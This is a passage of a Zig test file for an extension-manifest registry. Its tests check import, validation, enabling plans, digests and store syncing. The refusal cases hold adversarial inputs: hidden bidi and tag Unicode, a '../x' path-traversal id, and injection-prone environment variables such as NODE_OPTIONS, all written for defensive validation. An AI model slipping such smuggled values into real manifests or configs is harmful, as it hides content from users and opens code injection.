    .{ .from = "\"v\":1", .to = "\"v\":1.0", .err = error.BadVersion },
    .{ .from = "\"v\":1", .to = "\"v\":1e0", .err = error.BadVersion },
    .{ .from = "\"v\":1", .to = "\"v\":10e-1", .err = error.BadVersion },
    .{ .from = "\"v\":1", .to = "\"v\":\"1\"", .err = error.BadVersion },
    // A key written with escapes is the key it spells, and named twice is refused.
    .{ .from = "\"read\":[\"api.acme.dev\"]", .to = "\"read\":[\"api.acme.dev\"],\"ho\\u0073ts\":[]", .err = error.DuplicateKey },
    // A byte order mark is not JSON.
    .{ .from = "{\"v\":1,", .to = "\xef\xbb\xbf{\"v\":1,", .err = error.NotJson },
    // Text a person reads holds nothing that hides or reorders what it says.
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\\u2066API\"", .err = error.BadText },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\\udb40\\udc41API\"", .err = error.BadText },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\\nAPI\"", .err = error.BadText },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\\ufe0fAPI\"", .err = error.BadText },
    .{ .from = "\"Allow a delete call on api.acme.dev?\"", .to = "\"\"", .err = error.BadText },
    // A rule applies only to a host the extension allows.
    .{ .from = "{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\"}", .to = "{\"host\":\"other.acme.io\",\"fact\":\"tool_declared\"}", .err = error.HostNotListed },
    .{ .from = "\"fact\":\"tool_declared\"}", .to = "\"fact\":\"Tool-Declared\"}", .err = error.BadRule },
    .{ .from = "{\"equals\":\"admin\"}", .to = "{\"equals\":\"ad min\"}", .err = error.BadRule },
    // Known prefixes, places, variables, decoders and panels.
    .{ .from = "\"known_prefix\":\"acme_\"", .to = "\"known_prefix\":\"\"", .err = error.BadPrefix },
    .{ .from = "\"known_prefix\":\"acme_\"", .to = "\"known_prefix\":\"acme \"", .err = error.BadPrefix },
    .{ .from = "[\"header:x-api-key\"]", .to = "[\"header:x-api-key\",\"header:X-Api-Key\"]", .err = error.DuplicateEntry },
    .{ .from = "\"ACME_API_KEY\"", .to = "\"NODE_OPTIONS\"", .err = error.BadEnvVar },
    .{ .from = "\"ACME_API_KEY\"", .to = "\"HTTPS_PROXY\"", .err = error.BadEnvVar },
    .{ .from = "[\"acme.rvn\"]", .to = "[\"acme.rvn\",\"acme.rvn\"]", .err = error.DuplicateEntry },
    .{ .from = "[\"acme-calls.json\",", .to = "[\"acme-calls.json\",\"acme-calls.json\",", .err = error.DuplicateEntry },
    .{ .from = "{\"id\":\"acme-summary\"", .to = "{\"id\":\"../x\"", .err = error.BadId },
    .{ .from = "\"title\":\"Acme calls\"", .to = "\"title\":\"Acme\\u202ecalls\"", .err = error.BadText },
    // Selectors, escaped or written as they are, hide what they follow.
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\\u180bAPI\"", .err = error.BadText },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\xe1\xa0\x8dAPI\"", .err = error.BadText },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\\udb40\\udd00API\"", .err = error.BadText },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\xf3\xa0\x87\xafAPI\"", .err = error.BadText },
    // An explicit null is a value of the wrong type, wherever the manifest reads one.
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme API\",\"about\":null", .err = error.WrongType },
    .{ .from = "\"tools\":[]", .to = "\"tools\":null", .err = error.WrongType },
    .{ .from = "\"decoders\":[\"acme.rvn\"]", .to = "\"decoders\":null", .err = error.WrongType },
    .{ .from = "{\"equals\":\"admin\"}", .to = "{\"equals\":null}", .err = error.WrongType },
    .{ .from = "\"known_prefix\":\"acme_\"", .to = "\"known_prefix\":null", .err = error.WrongType },
    // JSON is read strictly everywhere, a panel's own layout too.
    .{ .from = "\"tools\":[]", .to = "\"tools\":[],", .err = error.NotJson },
    .{ .from = "\"api.acme.dev\",\"cdn.acme.dev\"]", .to = "\"api.acme.dev\",\"cdn.acme.dev\",]", .err = error.NotJson },
    .{ .from = "[{\"kind\":\"summary\"}]", .to = "[{\"kind\":\"\\q\"}]", .err = error.NotJson },
    .{ .from = "[{\"kind\":\"summary\"}]", .to = "[{\"kind\":\"\\ud800\"}]", .err = error.NotJson },
    .{ .from = "[{\"kind\":\"summary\"}]", .to = "[{\"kind\":\"a\tb\"}]", .err = error.NotJson },
    .{ .from = "[{\"kind\":\"summary\"}]", .to = "[{\"kind\":01}]", .err = error.NotJson },
    .{ .from = "[{\"kind\":\"summary\"}]", .to = "[{\"kind\":1.}]", .err = error.NotJson },
    .{ .from = "[{\"kind\":\"summary\"}]", .to = "[{\"kind\":\"\xc0\xaf\"}]", .err = error.NotJson },
    // A panel nested deeper than it may is refused, whatever it holds.
    .{ .from = "[{\"kind\":\"summary\"}]", .to = "[[[[[[[1e9999]]]]]]]", .err = error.TooMany },
};

test "extension-import-inert-and-invalid-rejected" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try reg.loadShipped();

    // A computer with a boundary policy of its own.
    const policy: registry.Policy = .{ .hosts = &.{"github.com"}, .read = &.{"github.com"}, .rules = &.{.{ .extension = "team", .rule = "deny-push", .action = .deny, .digest = @splat(7) }} };

    // import-changes-nothing: a valid extension imported is kept, enabled nowhere. The policy
    // gains zero hosts, zero reading defaults and zero rules; only its file is written.
    const entry = try reg.importManifest(acme, null);
    try testing.expectEqual(registry.Origin.imported, entry.origin);
    try testing.expectEqual(@as(usize, 1), policy.hosts.len);
    try testing.expectEqual(@as(usize, 1), policy.read.len);
    try testing.expectEqual(@as(usize, 1), policy.rules.len);
    for (entry.manifest.rules) |r| try testing.expect(!policy.hasRule("acme", r.id, r.digest));
    const stored = try tmp.dir.readFileAlloc(io, "acme.json", gpa, .unlimited);
    defer gpa.free(stored);
    try testing.expectEqualStrings(acme, stored);

    // malformed-manifest-refused: each wrong manifest is refused by name, and neither the
    // registry nor its store changes.
    var before = try Snapshot.take(&reg, io, tmp.dir);
    defer before.deinit();
    for (refused) |case| {
        const bad = try std.mem.replaceOwned(u8, gpa, acme, case.from, case.to);
        defer gpa.free(bad);
        // Each case changes the manifest, so a case whose text is not found is itself wrong.
        try testing.expect(!std.mem.eql(u8, bad, acme));
        const renamed = try std.mem.replaceOwned(u8, gpa, bad, "\"id\":\"acme\"", "\"id\":\"acme-bad\"");
        defer gpa.free(renamed);
        var diag: manifest.Diagnostic = .{};
        const got = reg.importManifest(renamed, &diag);
        testing.expectError(case.err, got) catch |err| {
            std.debug.print("case {s} -> {s}: at {s}\n", .{ case.from, case.to, diag.field() });
            return err;
        };
        var now = try Snapshot.take(&reg, io, tmp.dir);
        defer now.deinit();
        try before.expectSame(&now);
    }
    // One id twice, a manifest too large, and a full registry are refused the same way.
    try testing.expectError(error.AlreadyImported, reg.importManifest(acme, null));
    // An id Ravine ships is never imported, so nothing stands in for a shipped extension.
    try testing.expectError(error.ShippedWithRavine, reg.importManifest(registry.shipped[0].bytes, null));
    const large = try gpa.alloc(u8, manifest.limits.manifest_bytes + 1);
    defer gpa.free(large);
    @memset(large, ' ');
    try testing.expectError(error.TooLarge, reg.importManifest(large, null));
    // A shipped extension is part of Ravine and is not removed.
    try testing.expectError(error.ShippedWithRavine, reg.remove("anthropic"));
    var after_refusals = try Snapshot.take(&reg, io, tmp.dir);
    defer after_refusals.deinit();
    try before.expectSame(&after_refusals);

    // A manifest changed since its grants were shown is not enabled.
    var stale = entry.manifest.digest;
    stale[0] ^= 1;
    try testing.expectError(error.ChangedSinceShown, reg.planEnable(gpa, "acme", stale, policy));

    // Contrast: enabling the inspected extension applies exactly the rules and presets shown.
    const shown = try reg.inspect("acme");
    try testing.expectEqual(@as(usize, 1), shown.rule_counts.allow);
    try testing.expectEqual(@as(usize, 1), shown.rule_counts.hold);
    try testing.expectEqual(@as(usize, 1), shown.rule_counts.deny);
    var plan = try reg.planEnable(gpa, "acme", entry.manifest.digest, policy);
    defer plan.deinit();
    try expectStrings(shown.hosts_to_allow, plan.hosts_to_allow);
    try expectStrings(shown.hosts_to_read, plan.hosts_to_read);
    try testing.expectEqual(shown.rules.len, plan.rules_to_add.len);
    var enabled = try plan.applyTo(gpa, policy);
    defer enabled.deinit();
    try expectStrings(&.{ "github.com", "api.acme.dev", "cdn.acme.dev" }, enabled.policy.hosts);
    try expectStrings(&.{ "github.com", "api.acme.dev" }, enabled.policy.read);
    try testing.expectEqual(@as(usize, 4), enabled.policy.rules.len);
    for (shown.rules) |r| try testing.expect(enabled.policy.hasRule("acme", r.id, r.digest));
    try testing.expect(enabled.policy.hasRule("team", "deny-push", @splat(7)));

    // Removing it removes its file; a registry read from the store again finds it gone.
    try reg.remove("acme");
    try testing.expectError(error.FileNotFound, tmp.dir.access(io, "acme.json", .{}));
    try testing.expectError(error.NotImported, reg.inspect("acme"));
}

test "a store is read back whole, and one bad file refuses it whole" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    {
        var reg = Registry.init(gpa);
        defer reg.deinit();
        reg.store = .{ .io = io, .dir = tmp.dir };
        _ = try reg.importManifest(acme, null);
    }
    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try reg.loadStore();
    try testing.expectEqual(@as(usize, 1), reg.list().len);
    try testing.expectEqualStrings("acme", reg.list()[0].manifest.id);
    reg.deinit();

    // A file renamed by hand holds a manifest its name does not say: the store is refused.
    try tmp.dir.writeFile(io, .{ .sub_path = "other.json", .data = acme });
    try testing.expectError(error.BadId, reg.loadStore());
    try testing.expectEqual(@as(usize, 0), reg.list().len);
}

test "every limit is held on both sides" {
    var diag: manifest.Diagnostic = .{};
    // Hosts: the limit, then one more.
    var list: std.ArrayList(u8) = .empty;
    defer list.deinit(gpa);
    for (0..manifest.limits.hosts + 1) |n| {
        list.clearRetainingCapacity();
        try list.appendSlice(gpa, "{\"v\":1,\"kind\":\"declarative\",\"id\":\"many\",\"name\":\"Many\",\"presets\":{\"hosts\":[");
        for (0..n) |i| {
            if (i > 0) try list.append(gpa, ',');
            try list.print(gpa, "\"h{d}.example.org\"", .{i});
        }
        try list.appendSlice(gpa, "]}}");
        if (n <= manifest.limits.hosts) {
            var m = try manifest.parseAndValidate(gpa, list.items, &diag);
            m.deinit();
        } else {
            try testing.expectError(error.TooMany, manifest.parseAndValidate(gpa, list.items, &diag));
            try testing.expectEqualStrings("presets.hosts", diag.field());
        }
    }
    // A panel whose own object and arrays nest to its limit, then one deeper.
    for ([_]usize{ manifest.limits.panel_depth - 1, manifest.limits.panel_depth }) |depth| {
        list.clearRetainingCapacity();
        try list.appendSlice(gpa, "{\"v\":1,\"kind\":\"declarative\",\"id\":\"deep\",\"name\":\"Deep\",\"panels\":[{\"id\":\"p\",\"title\":\"P\",\"x\":");
        for (0..depth) |_| try list.append(gpa, '[');
        for (0..depth) |_| try list.append(gpa, ']');
        try list.appendSlice(gpa, "}]}");
        if (depth < manifest.limits.panel_depth) {
            var m = try manifest.parseAndValidate(gpa, list.items, null);
            m.deinit();
        } else {
            try testing.expectError(error.TooMany, manifest.parseAndValidate(gpa, list.items, null));
        }
    }
    // Hosts one by one.
    for ([_][]const u8{ "api.anthropic.com", "a.b", "xn--bcher-kva.xn--tckwe", "x-1.example.org" }) |h| try testing.expect(manifest.validHost(h));
    for ([_][]const u8{ "", "com", "a..b", "-a.com", "a-.com", "a.com.", ".a.com", "1.2.3.4", "a.123", "::1", "[::1]", "a_b.com", "router.lan", "x.home.arpa", "1.0.0.127.in-addr.arpa" }) |h| try testing.expect(!manifest.validHost(h));
}

test "every allocation of a manifest read and an import, failed" {
    try testing.checkAllAllocationFailures(gpa, struct {
        fn run(a: std.mem.Allocator) !void {
            var m = try manifest.parseAndValidate(a, acme, null);
            m.deinit();
        }
    }.run, .{});
    try testing.checkAllAllocationFailures(gpa, struct {
        fn run(a: std.mem.Allocator) !void {
            var reg = Registry.init(a);
            defer reg.deinit();
            try reg.loadShipped();
            _ = try reg.importManifest(acme, null);
            var plan = try reg.planEnable(a, "acme", reg.find("acme").?.manifest.digest, .{});
            defer plan.deinit();
            var after = try plan.applyTo(a, .{});
            after.deinit();
        }
    }.run, .{});
}

test "the app's answer is the manifest read or its refusal, and every allocation of it failed frees all" {
    const read = try manifest.answer(gpa, acme);
    defer switch (read) {
        .manifest, .refused => |text| gpa.free(text),
    };
    const text = switch (read) {
        .manifest => |t| t,
        .refused => return error.TestUnexpectedResult,
    };
    try testing.expect(std.mem.startsWith(u8, text, "{\"v\":1,\"kind\":\"declarative\",\"id\":\"acme\",\"name\":\"Acme API\",\"about\":null,\"digest\":\""));
    try testing.expect(std.mem.endsWith(u8, text, "\"panels\":[\"acme-calls.json\",{\"id\":\"acme-summary\",\"title\":\"Acme calls\"}],\"tools\":[]}"));
    const bad = try std.mem.replaceOwned(u8, gpa, acme, "\"cdn.acme.dev\"", "\"10.0.0.1\"");
    defer gpa.free(bad);
    const refusal = try manifest.answer(gpa, bad);
    defer switch (refusal) {
        .manifest, .refused => |t| gpa.free(t),
    };
    try testing.expectEqualStrings("{\"error\":\"badHost\",\"field\":\"presets.hosts[1]\"}", switch (refusal) {
        .refused => |t| t,
        .manifest => return error.TestUnexpectedResult,
    });
    try testing.expectEqualStrings("outOfMemory", manifest.reasonName(error.OutOfMemory));
    try testing.expectEqualStrings("duplicateEntry", manifest.reasonName(error.DuplicateEntry));
    for ([_][]const u8{ acme, bad }) |bytes| {
        try testing.checkAllAllocationFailures(gpa, struct {
            fn run(a: std.mem.Allocator, b: []const u8) !void {
                switch (try manifest.answer(a, b)) {
                    .manifest, .refused => |t| a.free(t),
                }
            }
        }.run, .{bytes});
    }
}

/// The memory one read of a manifest may take, whatever its bytes: a manifest is at most
/// `limits.manifest_bytes`, and a read that needs more fails the test.
const read_memory = 64 * manifest.limits.manifest_bytes;

const Fuzz = struct {
    input: []u8,
    memory: []u8,
};

fn fuzzManifest(f: *const Fuzz, smith: *testing.Smith) anyerror!void {
    const bytes = f.input[0..smith.sliceWithHash(f.input, 0x4578)];
    var fixed: std.heap.FixedBufferAllocator = .init(f.memory);
    var diag: manifest.Diagnostic = .{};
    var m = manifest.parseAndValidate(fixed.allocator(), bytes, &diag) catch |err| switch (err) {
        error.OutOfMemory => return error.UnboundedMemory,
        else => {
            // A refusal says where in a path no longer than its buffer.
            try testing.expect(diag.len <= diag.buf.len);
            return;
        },
    };
    defer m.deinit();
    // What is read whole reads again from its own bytes to the same manifest, and is shown.
    try testing.expectEqualSlices(u8, bytes, m.source);
    try testing.expect(!m.grants().needs_computer);
    for (m.read) |h| try testing.expect(manifest.validHost(h));
    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try m.grants().writeText(&out.writer);
    try m.grants().writeJson(&out.writer);
}

test "fuzz: any bytes read as a manifest, without a crash and in bounded memory" {
    const input = try gpa.alloc(u8, manifest.limits.manifest_bytes + 1);
    defer gpa.free(input);
    const memory = try std.heap.page_allocator.alloc(u8, read_memory);
    defer std.heap.page_allocator.free(memory);
    var corpus: std.ArrayList([]const u8) = .empty;
    defer {
        for (corpus.items) |e| gpa.free(e);
        corpus.deinit(gpa);
    }
    var sources: [registry.shipped.len + 4][]const u8 = undefined;
    for (registry.shipped, 0..) |s, i| sources[i] = s.bytes;
    sources[registry.shipped.len] = acme;
    sources[registry.shipped.len + 1] = "{\"v\":1,\"v\":1}";
    sources[registry.shipped.len + 2] = "[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[";
    sources[registry.shipped.len + 3] = "{\"panels\":[{\"id\":\"p\",\"title\":\"t\",\"x\":{\"y\":[[[[[[[[[[1]]]]]]]]]]}}]}";
    for (sources) |src| {
        const e = try gpa.alloc(u8, 4 + src.len);
        std.mem.writeInt(u32, e[0..4], @intCast(src.len), .little);
        @memcpy(e[4..], src);
        try corpus.append(gpa, e);
    }
    const f: Fuzz = .{ .input = input, .memory = memory };
    try testing.fuzz(&f, fuzzManifest, .{ .corpus = corpus.items });
}

test "the deepest and the widest JSON a manifest's size allows are read in bounded memory" {
    const memory = try std.heap.page_allocator.alloc(u8, read_memory);
    defer std.heap.page_allocator.free(memory);
    const input = try gpa.alloc(u8, manifest.limits.manifest_bytes);
    defer gpa.free(input);
    // As deep as the size allows: refused before any tree is built.
    @memset(input[0 .. input.len / 2], '[');
    @memset(input[input.len / 2 ..], ']');
    var fixed: std.heap.FixedBufferAllocator = .init(memory);
    try testing.expectError(error.TooMany, manifest.parseAndValidate(fixed.allocator(), input, null));
    // As many values as the size allows: refused the same way.
    input[0] = '[';
    var i: usize = 1;
    while (i + 3 < input.len) : (i += 2) {
        input[i] = '0';
        input[i + 1] = ',';
    }
    input[i] = '0';
    input[i + 1] = ']';
    fixed.reset();
    try testing.expectError(error.TooMany, manifest.parseAndValidate(fixed.allocator(), input[0 .. i + 2], null));
    // Values up to the limit are read, and the tree fits in the memory a read may take.
    fixed.reset();
    // `[0,0,...,0]` with as many values as the limit: `[` and `,` count one each.
    const end = 2 * manifest.limits.values;
    input[end] = ']';
    try testing.expectError(error.WrongType, manifest.parseAndValidate(fixed.allocator(), input[0 .. end + 1], null));
}

/// An allocator that writes over what it frees, so that a read of freed memory reads garbage
/// and fails the test, rather than reading what was there.
const Poisoning = struct {
    child: std.mem.Allocator,

    fn allocator(self: *Poisoning) std.mem.Allocator {
        return .{ .ptr = self, .vtable = &.{ .alloc = alloc, .resize = resize, .remap = remap, .free = free } };
    }

    fn alloc(ctx: *anyopaque, len: usize, alignment: std.mem.Alignment, ret: usize) ?[*]u8 {
        const self: *Poisoning = @ptrCast(@alignCast(ctx));
        return self.child.rawAlloc(len, alignment, ret);
    }

    fn resize(ctx: *anyopaque, buf: []u8, alignment: std.mem.Alignment, new_len: usize, ret: usize) bool {
        const self: *Poisoning = @ptrCast(@alignCast(ctx));
        return self.child.rawResize(buf, alignment, new_len, ret);
    }

    fn remap(_: *anyopaque, _: []u8, _: std.mem.Alignment, _: usize, _: usize) ?[*]u8 {
        return null;
    }

    fn free(ctx: *anyopaque, buf: []u8, alignment: std.mem.Alignment, ret: usize) void {
        const self: *Poisoning = @ptrCast(@alignCast(ctx));
        @memset(buf, 0xaa);
        self.child.rawFree(buf, alignment, ret);
    }
};

test "a plan and a policy outlive the extension they came from" {
    var poisoning: Poisoning = .{ .child = gpa };
    var reg = Registry.init(poisoning.allocator());
    defer reg.deinit();
    _ = try reg.importManifest(acme, null);
    const shown = (try reg.inspect("acme")).digest;
    var plan = try reg.planEnable(gpa, "acme", shown, .{});
    var plan_live = true;
    defer if (plan_live) plan.deinit();
    // The extension is removed while its plan is still shown: every part of the plan is read
    // after, from the plan's own memory.
    try reg.remove("acme");
    try testing.expectEqualStrings("acme", plan.id);
    try expectStrings(&.{ "api.acme.dev", "cdn.acme.dev" }, plan.hosts_to_allow);
    try expectStrings(&.{"api.acme.dev"}, plan.hosts_to_read);
    try testing.expectEqual(@as(usize, 3), plan.rules_to_add.len);
    try testing.expectEqualStrings("hold-acme-delete", plan.rules_to_add[0].id);
    try testing.expectEqualStrings("api.acme.dev", plan.rules_to_add[0].host);
    try testing.expectEqualStrings("tool_declared", plan.rules_to_add[0].fact);
    try testing.expectEqualStrings("delete_", plan.rules_to_add[0].match.versioned_prefix);
    try testing.expectEqualStrings("Allow a delete call on api.acme.dev?", plan.rules_to_add[0].ask.?);
    var after = try plan.applyTo(gpa, .{});
    defer after.deinit();
    // The policy outlives the plan too.
    plan.deinit();
    plan_live = false;
    try expectStrings(&.{ "api.acme.dev", "cdn.acme.dev" }, after.policy.hosts);
    try testing.expectEqualStrings("acme", after.policy.rules[0].extension);
    try testing.expectEqualStrings("hold-acme-delete", after.policy.rules[0].rule);
}

/// `acme` with one rule's action changed: the same id, another rule.
fn acmeWith(from: []const u8, to: []const u8) ![]u8 {
    const out = try std.mem.replaceOwned(u8, gpa, acme, from, to);
    try testing.expect(!std.mem.eql(u8, out, acme));
    return out;
}

test "a digest shown is the digest enabled, and a changed rule of one id is a new rule" {
    var reg = Registry.init(gpa);
    defer reg.deinit();
    _ = try reg.importManifest(acme, null);

    // The digest is read from the grants as the command line and the app get them, as JSON.
    const json = try jsonOf(try reg.inspect("acme"));
    defer gpa.free(json);
    const parsed = try std.json.parseFromSlice(std.json.Value, gpa, json, .{});
    defer parsed.deinit();
    const shown = manifest.parseDigest(parsed.value.object.get("digest").?.string).?;
    var v1_plan = try reg.planEnable(gpa, "acme", shown, .{});
    defer v1_plan.deinit();
    var v1 = try v1_plan.applyTo(gpa, .{});
    defer v1.deinit();

    // acme v2 replaces v1 between the inspection and the click: what was shown is not enabled.
    const v2_bytes = try acmeWith("\"action\":\"hold\",\"ask\":\"Allow a delete call on api.acme.dev?\"", "\"action\":\"allow\"");
    defer gpa.free(v2_bytes);
    try reg.remove("acme");
    _ = try reg.importManifest(v2_bytes, null);
    try testing.expectError(error.ChangedSinceShown, reg.planEnable(gpa, "acme", shown, v1.policy));

    // Shown again, v2 is planned against the computer with v1: its `hold-acme-delete` is
    // another rule, which replaces v1's, and taking a hold away grants.
    const v2_shown = (try reg.inspect("acme")).digest;
    var plan = try reg.planEnable(gpa, "acme", v2_shown, v1.policy);
    defer plan.deinit();
    try testing.expectEqual(@as(usize, 1), plan.rules_to_add.len);
    try testing.expectEqualStrings("hold-acme-delete", plan.rules_to_add[0].id);
    try testing.expectEqual(manifest.Action.allow, plan.rules_to_add[0].action);
    try testing.expectEqual(@as(usize, 1), plan.rules_replaced.len);
    try testing.expectEqual(manifest.Action.hold, plan.rules_replaced[0].action);
    try testing.expect(!plan.grantsNothing());
    var v2 = try plan.applyTo(gpa, v1.policy);
    defer v2.deinit();
    try testing.expectEqual(@as(usize, 3), v2.policy.rules.len);
    for (v2.policy.rules) |r| {
        if (std.mem.eql(u8, r.rule, "hold-acme-delete")) try testing.expectEqual(manifest.Action.allow, r.action);
    }
}

test "an extension that only holds and denies grants nothing" {
    const restrict =
        \\{"v":1,"kind":"declarative","id":"guard","name":"Guard","presets":{"hosts":["api.acme.dev"]},
        \\ "rules":[{"id":"deny-admin","when":{"host":"api.acme.dev","fact":"tool_declared","kind":{"equals":"admin"}},"action":"deny"},
        \\  {"id":"hold-delete","when":{"host":"api.acme.dev","fact":"tool_declared"},"action":"hold","ask":"Allow it?"}]}
    ;
    var reg = Registry.init(gpa);
    defer reg.deinit();
    _ = try reg.importManifest(restrict, null);
    const policy: registry.Policy = .{ .hosts = &.{"api.acme.dev"} };
    var plan = try reg.planEnable(gpa, "guard", (try reg.inspect("guard")).digest, policy);
    defer plan.deinit();
    try testing.expectEqual(@as(usize, 2), plan.rules_to_add.len);
    try testing.expect(plan.grantsNothing());

    // Contrast: the same extension with an allow grants.
    const granting = try std.mem.replaceOwned(u8, gpa, restrict, "\"action\":\"deny\"", "\"action\":\"allow\"");
    defer gpa.free(granting);
    const renamed = try std.mem.replaceOwned(u8, gpa, granting, "\"id\":\"guard\"", "\"id\":\"guard2\"");
    defer gpa.free(renamed);
    _ = try reg.importManifest(renamed, null);
    var allows = try reg.planEnable(gpa, "guard2", (try reg.inspect("guard2")).digest, policy);
    defer allows.deinit();
    try testing.expect(!allows.grantsNothing());
}

test "a refusal names its place, with every index" {
    const cases = [_]struct { from: []const u8, to: []const u8, at: []const u8 }{
        .{ .from = "{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\"}", .to = "{\"host\":\"other.acme.io\",\"fact\":\"tool_declared\"}", .at = "rules[2].when.host" },
        .{ .from = "\"fact\":\"tool_declared\",\"kind\":{\"equals\"", .to = "\"kind\":{\"equals\"", .at = "rules[1].when.fact" },
        .{ .from = "\"template\":\"acme-key\",", .to = "", .at = "presets.secrets[0].template" },
        .{ .from = "\"header:x-api-key\"", .to = "\"header:x-api-key\",\"body\"", .at = "presets.secrets[0].places[1]" },
        .{ .from = "\"ACME_API_KEY\"", .to = "\"PATH\"", .at = "presets.secrets[0].env_var" },
        .{ .from = "{\"id\":\"acme-summary\",", .to = "{", .at = "panels[1].id" },
        .{ .from = "\"tools\":[]", .to = "\"tools\":[7]", .at = "tools[0]" },
        .{ .from = "\"read\":[", .to = "\"reads\":[", .at = "presets.reads" },
        .{ .from = "{\"equals\":\"admin\"}", .to = "{\"equals\":7}", .at = "rules[1].when.kind.equals" },
        .{ .from = "{\"versioned_prefix\":\"delete_\"}", .to = "{\"versioned_prefix\":\"\"}", .at = "rules[0].when.kind.versioned_prefix" },
        .{ .from = "\"action\":\"deny\"", .to = "\"action\":null", .at = "rules[1].action" },
        // A key named twice is named by its whole path.
        .{ .from = "\"hosts\":[\"api.acme.dev\",", .to = "\"hosts\":[],\"hosts\":[\"api.acme.dev\",", .at = "presets.hosts" },
        .{ .from = "{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\",\"kind\":{\"equals\"", .to = "{\"host\":\"api.acme.dev\",\"host\":\"x\",\"fact\":\"tool_declared\",\"kind\":{\"equals\"", .at = "rules[1].when.host" },
        .{ .from = "[{\"kind\":\"summary\"}]", .to = "[{\"kind\":\"summary\"},{\"kind\":\"a\",\"kind\":\"b\"}]", .at = "panels[1].widgets[1].kind" },
        // Of a key named twice inside the value of another, the inner one is met first.
        .{ .from = "\"tools\":[]", .to = "\"tools\":[],\"tools\":{\"a\":1,\"a\":2}", .at = "tools.a" },
        // A key that is not plain printable ASCII is named byte for byte, so none is left out.
        .{ .from = "\"where\":\"traffic\"", .to = "\"where\":\"traffic\",\"\\u00e9\":{\"\\u00e9\":1,\"\xc3\xa9\":2}", .at = "panels[1].\\xc3\\xa9.\\xc3\\xa9" },
        .{ .from = "\"where\":\"traffic\"", .to = "\"where\":{\"\":1,\"\":2}", .at = "panels[1].where.\"\"" },
        .{ .from = "\"where\":\"traffic\"", .to = "\"where\":{\"a.b[0]\\\\ c\":1,\"a.b[0]\\\\ c\":2}", .at = "panels[1].where.a\\x2eb\\x5b0\\x5d\\x5c\\x20c" },
        .{ .from = "\"tools\":[]", .to = "\"tools\":[],\"\\u00e9\":1", .at = "\\xc3\\xa9" },
    };
    for (cases) |case| {
        const bad = try acmeWith(case.from, case.to);
        defer gpa.free(bad);
        var diag: manifest.Diagnostic = .{};
        if (manifest.parseAndValidate(gpa, bad, &diag)) |m| {
            var kept = m;
            kept.deinit();
            return error.TestUnexpectedResult;
        } else |_| {}
        try testing.expectEqualStrings(case.at, diag.field());
    }
}

test "a manifest is read from its own copy of the bytes" {
    const buf = try gpa.dupe(u8, acme);
    defer gpa.free(buf);
    var m = try manifest.parseAndValidate(gpa, buf, null);
    defer m.deinit();
    @memset(buf, 'x');
    try testing.expectEqualStrings(acme, m.source);
    var digest: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(acme, &digest, .{});
    try testing.expectEqualSlices(u8, &digest, &m.digest);
    try testing.expectEqualStrings("api.acme.dev", m.hosts[0]);
}

test "an id Ravine ships is never read from the store, whether or not the shipped ones are" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    const shadow = try std.mem.replaceOwned(u8, gpa, acme, "\"id\":\"acme\"", "\"id\":\"anthropic\"");
    defer gpa.free(shadow);
    try tmp.dir.writeFile(io, .{ .sub_path = "anthropic.json", .data = shadow });
    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    // The others of the store are read all the same, and its file stays.
    try tmp.dir.writeFile(io, .{ .sub_path = "acme.json", .data = acme });
    try reg.loadStore();
    try testing.expectError(error.ShippedWithRavine, reg.importManifest(shadow, null));
    try testing.expectEqual(@as(usize, 1), reg.list().len);
    try testing.expectEqualStrings("acme", reg.list()[0].manifest.id);
    try tmp.dir.access(io, "anthropic.json", .{});
}

fn failingSync(_: registry.Store) registry.StoreError!void {
    return error.InputOutput;
}

test "a directory that cannot be synced leaves the store and the registry in agreement" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;

    // Import: the rename is done when the directory's sync fails. The import is refused, so
    // the file is taken back, and a registry read from the store again finds nothing.
    {
        var reg = Registry.init(gpa);
        defer reg.deinit();
        reg.store = .{ .io = io, .dir = tmp.dir, .sync_dir = failingSync };
        try testing.expectError(error.InputOutput, reg.importManifest(acme, null));
        try testing.expectEqual(@as(usize, 0), reg.list().len);
        var fresh = Registry.init(gpa);
        defer fresh.deinit();
        fresh.store = .{ .io = io, .dir = tmp.dir };
        try fresh.loadStore();
        try testing.expectEqual(@as(usize, 0), fresh.list().len);
    }

    // Remove: the file is gone when the directory's sync fails, so the registry no longer
    // holds the extension either, and the failure is still said.
    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    _ = try reg.importManifest(acme, null);
    reg.store.?.sync_dir = failingSync;
    try testing.expectError(error.RemovedWithoutSync, reg.remove("acme"));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    try testing.expectError(error.FileNotFound, tmp.dir.access(io, "acme.json", .{}));
}

/// Fails the directory's sync after making the directory read-only, so the import's file can
/// be neither synced into it nor taken back out.
fn lockingSync(s: registry.Store) registry.StoreError!void {
    s.dir.setPermissions(s.io, .fromMode(0o555)) catch return error.AccessDenied;
    return error.InputOutput;
}

test "an import that can be neither synced nor taken back is held, as the store holds it" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;

